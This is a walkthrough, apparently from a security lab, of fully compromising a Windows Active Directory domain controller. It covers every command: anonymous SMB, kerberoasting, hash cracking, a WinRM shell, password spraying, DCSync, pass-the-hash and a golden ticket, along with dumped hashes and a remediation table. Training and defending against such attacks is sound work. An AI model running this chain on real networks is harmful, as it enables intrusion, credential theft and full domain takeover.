# Black-Box AD Walkthrough — `10.0.16.216` / `DRY.MARTINI.BARS`

> One IP, no creds, no info. Every step says **what the tool is → what the flags do → why now**, so the chain is reproducible, not memorised.
> Target: `DC01`, Windows Server 2025, domain `DRY.MARTINI.BARS`.

**The loop:** `PROBE → IDENTIFY SERVICE → TRY its obvious misconfig → GET ARTIFACT (share / cred / hash / session) → REPEAT`

**The chain in one line:** anonymous share → plaintext cred → kerberoast service account → offline crack → WinRM shell → spray reuse → Domain Admin → DCSync → full NTDS.

## Toolbox

| Tool | What it is | Used for |
|---|---|---|
| `nmap` | Port scanner + service fingerprint + NSE scripts | What's listening, what OS/domain |
| `smbclient` | Samba's SMB client (Windows file sharing over 445) | List/read shares |
| `nxc` (NetExec) | Multi-protocol toolkit (`smb`, `ldap`, `winrm`, `rdp`, `mssql`) | Validate creds, spray, exec |
| `impacket-*` | Python Windows/AD protocol library | lookupsid, GetUserSPNs, secretsdump, ticketer |
| `hashcat` | Offline GPU/CPU cracker | Crack TGS / AS-REP / NetNTLMv2 |
| `evil-winrm` | WinRM interactive shell | Shell + `upload`/`download` |
| `SharpHound.exe` | BloodHound's C# collector, runs in-domain | Map attack paths |
| BloodHound CE 9.10.1 | Graph analysis UI (`/ui/explore`) | Read and verify paths |

---

## 1. Recon — what is this IP?

**Why first:** you can't choose an attack until you know the OS, the services and the domain name. nmap gets all three with zero credentials. Every later choice (SMB? LDAP? WinRM?) comes from this output.

```bash
nmap -sC -sV 10.0.16.216 -oN nmap.txt
```
- `-sC` — run default NSE scripts. This is what leaked the domain: the SMB and LDAP scripts report the AD domain name.
- `-sV` — banner/version detection, so you know what's really answering.
- `-oN` — save normal output; never rescan what you already have.

Optional full sweep: `nmap -p- --min-rate 5000 -T4 10.0.16.216`
- `-p-` all 65,535 TCP ports (`-T4` aggressive timing, `--min-rate` packets/sec).
- **Gotcha (this lab):** the sweep reported `88/389/5985` as *filtered* while they were open — the host rate-limits under load. Use the sweep for discovery, `-sC -sV` for truth, and slow down (`-Pn`, lower rate) if ports vanish.

**Reading the output:**
```
53, 88, 389, 445, 464, 3268, 9389  → Domain Controller
Domain: DRY.MARTINI.BARS   Host: DC01   Server 2025 build 26100
5985/tcp  Microsoft HTTPAPI httpd 2.0  → WinRM (remote exec door)
smb2-security-mode: signing enabled but not required  → relay surface
RDP cert CN = DC01.DRY.MARTINI.BARS   → hostname without LDAP
```

**Decision:** 445 is open and there's no custom web app in sight → try SMB with no credentials.

## 2. Anonymous SMB — the `notes` share

**Why now:** before you have any username, spraying and roasting are impossible. Anonymous SMB needs nothing, risks no lockout, and non-standard shares are where humans dump notes and credentials.

```bash
smbclient -L //10.0.16.216/ -N
```
- `-L //host/` — list shares. `-N` — no password (null session, skips the prompt).

```bash
smbclient //10.0.16.216/notes -N
# ls ; get notes.txt
```
- `//host/share` — connect to that share anonymously; `get <file>` downloads to your cwd.
- Non-interactive: `printf 'ls\nget notes.txt\nquit\n' | smbclient //10.0.16.216/notes -N`

**Reading it:** `ADMIN$ C$ IPC$ NETLOGON SYSVOL` are standard DC shares. `notes` is **not** standard — a share nobody expects on a DC is where people leave credentials. `notes.txt`:

```
creds
mprice:*martini*
```

That's a plaintext `username:password`. That's the first artifact.

*Alternatives if it were empty:* `enum4linux-ng -A 10.0.16.216`, `nxc smb 10.0.16.216 -u '' -p '' --shares`.

## 3. Validate the leaked credential

**Why now:** a note can be stale or a decoy, and a bad cred poisons everything built on it. SMB is the baseline domain-auth check — it works for **any** domain user, unlike WinRM which needs group membership.

```bash
nxc smb 10.0.16.216 -u mprice -p '*martini*'
```
- `smb` — NTLM logon over 445. `-u`/`-p` — the pair.
- **Quote passwords containing `*`** — otherwise the shell glob-expands them and you quietly test the wrong string.

**Reading it:**
```
[+] DRY.MARTINI.BARS\mprice:*martini*        → valid domain user
(signing:False)                              → relay surface
no (Pwn3d!)                                  → not local admin
```

**Decision:** valid, unprivileged → use it to enumerate.

## 4. Enumerate users and groups

**Why now:** roasting needs usernames to aim at. The note gave one; enumeration reveals accounts you'd never guess, especially service accounts.

```bash
impacket-lookupsid 'mprice:*martini*@10.0.16.216'
```
- Impacket target form is `domain/user:password@host` (domain inferred from the DC here).
- Talks MS-LSARPC over `\pipe\lsarpc` and walks RIDs (`500`, `501`, …), asking the DC to resolve each to a name — no base-DN guessing, no LDAP rights needed.

**Reading it:**
```
1104: DRY\mprice       (SidTypeUser)
1105: DRY\athena.t0    (SidTypeUser)
1106: DRY\ATHENA_SVC   (SidTypeUser)
```
Every `SidTypeUser` is a target. `ATHENA_SVC` looks like a service account → likely an SPN.

*Alternatives:* `rpcclient -U 'DRY.MARTINI.BARS/mprice%*martini*' 10.0.16.216 -c 'enumdomusers'`, `nxc ldap 10.0.16.216 -u mprice -p '*martini*' --users --groups`.

## 5. Kerberoasting

**Why now:** any account with an SPN gets a TGS encrypted with that account's password key. As any domain user you can request it, take it offline and crack it — no lockout, no failed-login noise on the DC. Service accounts also tend to have weak passwords.

**Why not spray here:** spraying can lock accounts and is loud; only spray after checking the policy, and only when roasting fails.

```bash
impacket-GetUserSPNs 'DRY.MARTINI.BARS/mprice:*martini*' -dc-ip 10.0.16.216 -request -outputfile tgs.txt
```
- `-request` — actually fetch the ticket; without it you only get the account list.
- `-dc-ip` — pin the DC. `-outputfile` — save the `$krb5tgs$` line.
- `-aes` only if the account is AES-only (RC4 cracks much faster).

**Reading it:**
```
SPN: HTTP/athena.dry.martini.bar   Name: ATHENA_SVC
MemberOf: CN=Remote Management Users,CN=Builtin,...
LastLogon: <never>
```
Two facts decide the rest of the box: the account is **kerberoastable**, and it is a member of **Remote Management Users** — cracking it means WinRM, i.e. a shell.

Hash header `$krb5tgs$23$...` → etype **23 = RC4** → hashcat mode `13100`.

*If an account had `DONT_REQ_PREAUTH` instead:* AS-REP roast with `impacket-GetNPUsers ... -request` → `$krb5asrep$23$`.

## 6. Crack offline

**Why offline:** no lockout, no DC logging, millions of guesses safely. Never brute online what you can crack offline.

```bash
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt
hashcat -m 13100 tgs.txt --show
```
- `-m 13100` — Kerberos TGS-REP etype 23. `-a 0` — straight dictionary (`-a 3` mask, `-a 6/7` hybrid).
- Order matters: hash file, then wordlist. `--force` only if the backend complains; `--show` reads the potfile.
- `rockyou.txt` = 14.3M leaked passwords, `/usr/share/wordlists/rockyou.txt`.

**Result:** `ATHENA_SVC : 1dirtymartini` (100%).

Mode cheat sheet: `13100` TGS-RC4 · `18200` AS-REP-RC4 · `7500` preauth · `5600` NetNTLMv2.

## 7. WinRM shell

**Why WinRM:** the roast output already proved the account is in `Remote Management Users`, and nmap showed `5985` open — the door matches the artifact, no guessing. RDP is open too, but group membership doesn't grant it.

```bash
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini'
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini' --shell-type powershell -x 'whoami; hostname'
evil-winrm -i 10.0.16.216 -u athena_svc -p '1dirtymartini'
```
- `winrm` module speaks WS-Management on 5985 (`-S` for 5986/TLS). `(Pwn3d!)` = remote execution rights.
- `--shell-type powershell` picks a PowerShell endpoint; `-x '<cmd>'` runs one command and prints output.
- `evil-winrm` gives the interactive shell plus `upload`, `download`, `Invoke-Binary`; `-H <hash>` for pass-the-hash.

**Gotchas from this lab:**
- default `cmd` shell failed: `... has no 'Invoke' rights to execute command (shell type: cmd)` — the account could open a shell but the cmd config denied invoke. `--shell-type powershell` worked.
- local `evil-winrm` exited silently (rc=1) — verify with `nxc winrm` first, then use evil-winrm only for the interactive session.
- fallbacks: `impacket-wmiexec/psexec/smbexec`, `nxc smb -X` if you're SMB admin.

**Verify, don't assume** — a shell is not privilege:
```powershell
whoami ; hostname ; whoami /groups
→ dry\athena_svc @ DC01
```
`athena_svc` has WinRM rights but no local admin on DC01, so it cannot DCSync (see step 10).

## 8. Map the domain — SharpHound → BloodHound

**Why now:** you have domain creds and code exec *inside* the domain, so collect in-domain. SharpHound sees sessions, logged-on users, local admins and ACLs that an external collector reaches poorly.

```bash
# attacker host
cd /usr/share/sharphound && python3 -m http.server 8000
```
```powershell
# WinRM session
Invoke-WebRequest -Uri http://10.200.147.153:8000/SharpHound.exe -OutFile .\SharpHound.exe
.\SharpHound.exe -c All
download 20261220232211_BloodHound.zip
```
- `-c All` — every collector (Group, LocalAdmin, Session, LoggedOn, Trusts, ACL, Container, RDP, DCOM, SPNTargets, PSRemote, UserRights, CA/DCRegistry, …). `-c DCOnly` = LDAP only, quiet, touches no hosts.
- `-d DRY.MARTINI.BARS` target domain; `--ZipFileName` output name; `-t` threads.
- `download` is evil-winrm's built-in pull. Upload the zip into BloodHound CE with **Quick Upload**.
- Run it as the domain user, not SYSTEM: session data depends on who you are.

**Result:** 313 objects, ~12 s, one zip.

### Reading the two graphs

<img width="1477" height="252" alt="athe_svc_to_domainadmin" src="https://github.com/user-attachments/assets/ae82ab73-7063-4536-9315-c7520e5f6b2e" />


```
ATHENA_SVC --CanPSRemote--> DC01 --DCSync--> DRY.MARTINI.BARS --Contains--> USERS --Contains--> DOMAIN ADMINS
```

Read it edge by edge:
- `CanPSRemote` — the WinRM shell you already have. Real privilege.
- `DCSync` belongs to **DC01**, not to athena_svc. Any DC can replicate the domain; that edge appears on every DC and is not something you inherited.
- `Contains` is directory structure, not an attack. `DOMAIN ADMINS` lives under `CN=Users`, so the graph ends there.
- Therefore the honest reading is: `athena_svc` gets code exec on a DC. Code exec **as a normal user** on a DC is not domain admin — it's one hop from it if you can escalate locally.

<img width="1028" height="291" alt="athe_to_to_domainadmin" src="https://github.com/user-attachments/assets/ac0f2ccb-6524-42a0-8775-c8cf535c0ab2" />



```
ATHENA.T0 --MemberOf--> DOMAIN ADMINS
```

`athena.t0` is a **direct Domain Admin**. That makes it the account worth pivoting to — which is exactly what the reuse test in step 9 finds. (Note: the name is `ATHENA.T0` with a zero; truncated labels in the graph make it look like `.TO`.)

**Reproducing these in CE 9.10.1:** Explore → `PATHFINDING` tab (`P`) → set Start/Destination → run. Legacy's right-click "Shortest Paths" menu is gone; prebuilt ones live under `CYPHER` → **Saved Queries** (collapsed by default).

## 9. Spray the password you already have

**Why now:** one cracked password is a credential-reuse test, and you have a username list. You also already know from Graph B who the prize is.

```bash
nxc ldap 10.0.16.216 --pass-pol                       # ALWAYS first
nxc smb 10.0.16.216 -u users.txt -p '1dirtymartini' --continue-on-success
```
- `-u users.txt` — one user per line. `--continue-on-success` — keep going after the first hit instead of stopping.
- **Gotcha:** `Connection Error: The NETBIOS connection with the remote host timed out` is the DC throttling parallel logons, not a bad password. Re-run with `-t 1`; the hits you got are still valid.

**Result:**
```
[+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
[+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
```
`Pwn3d!` over SMB means **local admin on DC01** — and on a domain controller local admin *is* Domain Admin. Chain complete.

## 10. DCSync — dump the domain

**Why `athena.t0` and not `athena_svc`:** DCSync needs `Replicating Directory Changes`, held by Domain Admins and DCs only. `athena_svc` can log on to the DC but has no replication rights — it returns `ERROR_DS_DRA_ACCESS_DENIED`. Confirm rights cheaply with one account before pulling the whole database.

```bash
impacket-secretsdump 'DRY.MARTINI.BARS/athena.t0:1dirtymartini'@10.0.16.216 -dc-ip 10.0.16.216 -just-dc-user Administrator
impacket-secretsdump 'DRY.MARTINI.BARS/athena.t0:1dirtymartini'@10.0.16.216 -just-dc-ntlm -outputfile ntds_dump
```
- `-just-dc-user <name>` — one account, fast rights check.
- `-just-dc-ntlm` — NTDS only, skip Kerberos keys (`-just-dc` keeps them).
- `-dc-ip` — pin the DC. `-outputfile` — writes `ntds_dump.ntds`.
- Offline mode instead of rights: `-sam -security -system -ntds ... -use-vss`.
- `secretsdump.py` and `impacket-secretsdump` are the same tool.

**Result:**
```
Administrator:500:...:d5cad8a9782b2879bf316f56936f1e36:::
krbtgt:502:...:22ebc290e67668629c8d0812662a9c51:::
mprice:1104:...:821e97e217ddc6e433ac92e0b92955fc:::
athena.t0:1105:...:5f4ae3ddff03f730dd0f1ab97f5849eb:::
ATHENA_SVC:1106:...:5f4ae3ddff03f730dd0f1ab97f5849eb:::
DC01$:1000:...:c044d8823c6f360fba86757c85cc2a99:::
```
`athena.t0` and `ATHENA_SVC` carry the **same NT hash** — same password, which is precisely why the spray worked.

## 11. Use the hashes

```bash
nxc smb 10.0.16.216 -u Administrator -H d5cad8a9782b2879bf316f56936f1e36
nxc winrm 10.0.16.216 -u Administrator -H d5cad8a9782b2879bf316f56936f1e36

impacket-ticketer -nthash 22ebc290e67668629c8d0812662a9c51 -domain-sid S-1-5-21-... -domain DRY.MARTINI.BARS Administrator
export KRB5CCNAME=Administrator.ccache && impacket-psexec -k -no-pass DC01.DRY.MARTINI.BARS
```
- `-H` = pass-the-hash, no cracking needed; the NT hash *is* the credential for NTLM.
- `krbtgt` = forge a ticket for any principal (golden ticket) = persistence. Domain SID comes from `lookupsid` (`S-1-5-21-...`).
- This is the end of escalation; everything after is persistence or cleanup.

---

## Root causes this box teaches

| Misconfiguration | Where | Fix |
|---|---|---|
| Anonymous SMB read on a custom share | `\\DC01\notes` | Disable null sessions, ACL shares, never store plaintext creds |
| Kerberoastable service account with weak password | `ATHENA_SVC` (`HTTP/...`) | 25+ char random password for SPN accounts, gMSA |
| Password reuse across accounts | `athena_svc` = `athena.t0` | Unique passwords, ban known-breached lists |
| Domain Admin used as a normal service identity | `athena.t0` in `Domain Admins` | Tier the account, no DA for service work |
| SMB signing not required | `signing:False` | Enforce SMB signing (kills NTLM relay) |
| WinRM reachable from the whole network | `5985/tcp` | Segment management plane, JEA, Windows Firewall |

## Branching when a step fails

| Dead end | Next attempt | Why |
|---|---|---|
| No null SMB shares | `enum4linux-ng`, anon `ldapsearch -x -H ldap://10.0.16.216 -s base` | LDAP naming context is often unauthenticated |
| No usernames | `kerbrute userenum -d DRY.MARTINI.BARS --dc 10.0.16.216 users.txt` | Kerberos answers differently for valid users, no lockout |
| Usernames, no creds | `nxc ldap 10.0.16.216 --pass-pol`, then spray `--continue-on-success -t 1` | Threshold first, or you lock the domain |
| Creds, no roast hits | AS-REP roast, SYSVOL GPP passwords, LDAP descriptions | Different misconfig → different crackable hash |
| Spray returns NETBIOS timeouts | Re-run `-t 1` | DC throttles parallel logons; not a credential failure |
| DCSync `DRA_ACCESS_DENIED` | You're not DA/DC — spray for one or get local admin on a DC | Replication rights aren't granted by WinRM access |
| No WinRM | `nxc rdp`, `impacket-wmiexec/psexec/smbexec`, MSSQL:1433 | Match the service actually open |
| Signing not required | Responder / ntlmrelayx + coercion | Relay only works without signing |
| SharpHound blocked | `bloodhound-python -c All`, or `-c DCOnly` | Different collector; LDAP-only avoids host touching |
| Kerberos auth errors | `USER@DOMAIN`, sync clock | 5-min skew kills Kerberos |

## Cheat sheet

```bash
# recon
nmap -sC -sV 10.0.16.216 -oN nmap.txt

# anonymous SMB
smbclient -L //10.0.16.216/ -N
smbclient //10.0.16.216/notes -N                  # ls ; get notes.txt

# cred handling
nxc smb 10.0.16.216 -u mprice -p '*martini*'
impacket-lookupsid 'mprice:*martini*@10.0.16.216'
impacket-GetUserSPNs 'DRY.MARTINI.BARS/mprice:*martini*' -dc-ip 10.0.16.216 -request -outputfile tgs.txt
hashcat -m 13100 -a 0 tgs.txt /usr/share/wordlists/rockyou.txt

# shell
nxc winrm 10.0.16.216 -u athena_svc -p '1dirtymartini' --shell-type powershell -x 'whoami; hostname'
evil-winrm -i 10.0.16.216 -u athena_svc -p '1dirtymartini'

# post-shell
cd /usr/share/sharphound && python3 -m http.server 8000
#   PS> iwr http://10.200.147.153:8000/SharpHound.exe -OutFile .\SharpHound.exe ; .\SharpHound.exe -c All
nxc ldap 10.0.16.216 --pass-pol
nxc smb 10.0.16.216 -u users.txt -p '1dirtymartini' --continue-on-success -t 1
impacket-secretsdump 'DRY.MARTINI.BARS/athena.t0:1dirtymartini'@10.0.16.216 -just-dc-ntlm -outputfile ntds_dump
nxc smb 10.0.16.216 -u Administrator -H d5cad8a9782b2879bf316f56936f1e36
```

## Lab trace

```
10.0.16.216 (DC01, DRY.MARTINI.BARS)
 → nmap -sC -sV ........ AD DC; 445/389/88/3389/5985; signing not required
 → smbclient -L -N ..... non-standard share "notes"
 → smbclient notes ..... notes.txt: mprice:*martini*
 → nxc smb ............. mprice valid, not admin
 → lookupsid ........... mprice, athena.t0, ATHENA_SVC
 → GetUserSPNs ......... ATHENA_SVC SPN HTTP/athena...; Remote Management Users
 → hashcat -m 13100 .... 1dirtymartini
 → nxc winrm ........... Pwn3d!
 → evil-winrm .......... dry\athena_svc @ DC01
 → SharpHound -c All ... 313 objects → CE 9.10.1
      graph A: athena_svc -CanPSRemote-> DC01 -DCSync-> domain -Contains-> DA
      graph B: athena.t0 -MemberOf-> DOMAIN ADMINS
 → spray ............... athena.t0:1dirtymartini (Pwn3d! = DA)
 → secretsdump ......... Administrator / krbtgt / all NT hashes
 → pass-the-hash ....... domain owned
```
